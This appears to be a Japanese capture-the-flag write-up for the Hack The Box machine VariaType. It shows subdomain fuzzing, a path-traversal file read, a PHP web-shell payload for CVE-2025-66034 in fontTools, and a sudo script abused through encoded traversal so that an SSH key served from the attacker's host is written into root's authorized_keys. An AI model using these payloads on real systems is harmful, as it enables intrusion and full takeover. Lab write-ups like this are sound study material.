# VariaType

| | |
|---|---|
| OS | Linux (Debian) |
| Difficulty | Hard |
| 攻略日 | 2026-06 |
| 主要テクニック | パストラバーサルによる情報開示 / fontTools varlib の書き込みプリミティブ (CVE-2025-66034) / sudo スクリプトのパストラバーサルで authorized_keys 書き込み (root) |

## Recon

ポート80 (nginx 1.22.1)。`variatype.htb` は `.designspace` を読み込む可変フォント生成ツール。vhost を ffuf で探すと `portal.variatype.htb`（Validation Dashboard）が見つかる。

```
ffuf -w subdomains-top1million-20000.txt -u http://variatype.htb/ -H "Host: FUZZ.variatype.htb" -fs 169
# => portal.variatype.htb
```

## Foothold

### パストラバーサルによる情報開示

portal の `download.php?f=` がパストラバーサルに脆弱。nginx 設定や `/etc/passwd` を読める。

![](../img/VariaType_01.png)

![](../img/VariaType_20.png)

`/etc/passwd` からシェル持ちユーザ `steve` を確認。git リポジトリも見つかり、`git log` に自動検証パイプライン用の gitbot ユーザ追加コミットがある。

![](../img/VariaType_22.png)

### CVE-2025-66034 (fontTools varlib の書き込みプリミティブ)

fontTools の varlib は `.designspace` を処理する際、特定要素を使って任意ファイルを書き込めてしまう。`<labelname>` の CDATA に PHP を仕込むと、生成されたフォント／ファイルに Web シェルが埋め込まれる。

```xml
<labelname xml:lang="en"><![CDATA[<?php echo shell_exec($_GET['cmd']);?>]]]]><![CDATA[>]]></labelname>
```

生成物が公開ディレクトリに置かれ、`test.php?cmd=` でコマンド実行できる。

![](../img/VariaType_24.png)

フォント生成の自動アーカイブ処理は steve 権限で動くため、ここからリバースシェルで steve を取得。

```
steve@variatype:/tmp/ffarchive-...$ id
uid=1000(steve) gid=1000(steve)
```

> 補足: 「ファイルを解析するだけ」の処理でも、解析器にファイル書き込みのプリミティブがあると任意ファイル作成＝RCEに化ける。入力フォーマット（designspace/XML系）の解析器は書き込み副作用に注意。

## Privilege Escalation

### sudo スクリプトのパストラバーサル → authorized_keys 書き込み

```
$ sudo -l   # as steve
(root) NOPASSWD: /usr/bin/python3 /opt/font-tools/installvalidator.py <url>
```

`installvalidator.py` は指定URLから「プラグイン」をダウンロードして所定パスに設置する。設置先がURL由来で正規化されないため、**URLエンコードしたパストラバーサル**で設置先を `/root/.ssh/authorized_keys` に向けられる。

手元で自分の公開鍵を配信し、それを authorized_keys として書き込ませる。

```
# attacker: python3 -m http.server 8000 で id_rsa.pub を配信
sudo /usr/bin/python3 /opt/font-tools/installvalidator.py \
  'http://10.10.16.4:8000/%2froot%2f.ssh%2fauthorized_keys'
# => [INFO] Plugin installed at: /root/.ssh/authorized_keys
```

自分の鍵で root として SSH ログイン。

```
$ ssh -i id_rsa root@10.129.244.202
root@variatype:~# id
uid=0(root) gid=0(root) groups=0(root)
```

> 補足: ダウンロード先・設置先をユーザ入力（URL）から組み立てる実装は、`%2f` などエンコードされたパストラバーサルで任意パスに書ける。root が書くファイルを `authorized_keys` に向ければ鍵を注入して root ログインできる。

## Lessons Learned

- vhost/サブドメイン探索は必須。別アプリ（portal）に脆弱性があることが多い。
- パストラバーサルで設定ファイルや `/etc/passwd`、git 履歴を読み、次の手がかり（ユーザ・認証情報）を得る。
- ファイルを「解析するだけ」の処理でも、書き込みプリミティブ（CVE-2025-66034）があれば RCE になる。
- root 実行スクリプトがURLから設置先を決めるなら、エンコードしたパストラバーサルで `authorized_keys` に鍵を書き込んで root を取る。
